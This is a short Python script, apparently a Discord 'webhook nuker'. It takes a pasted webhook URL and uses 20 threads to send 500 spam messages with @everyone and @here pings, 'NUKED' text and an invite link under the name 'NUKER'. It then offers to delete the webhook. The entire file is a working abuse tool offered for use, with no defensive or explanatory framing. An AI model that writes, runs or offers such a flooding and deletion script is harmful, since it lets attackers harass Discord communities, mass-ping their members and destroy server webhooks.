#!/usr/bin/env python3
"""Paste a Discord webhook URL -> floods that channel with @everyone spam."""
import requests, random
from concurrent.futures import ThreadPoolExecutor

MSGS = ["💣💥 NUKED 💥💣", "@everyone @here NUKED", "💀💀💀💀💀", "https://discord.gg/nuked", "💣 @everyone 💣"]

url = input("Paste webhook URL: ").strip()

def spam():
    try:
        requests.post(url, json={"content": random.choice(MSGS), "username": "NUKER 💣"}, timeout=5)
    except Exception:
        pass

with ThreadPoolExecutor(max_workers=20) as ex:
    for _ in range(500):
        ex.submit(spam)
print("[+] Spammed 500 messages")
if input("Delete webhook? y/n: ").strip().lower() == "y":
    requests.delete(url)
    print("[+] Webhook deleted")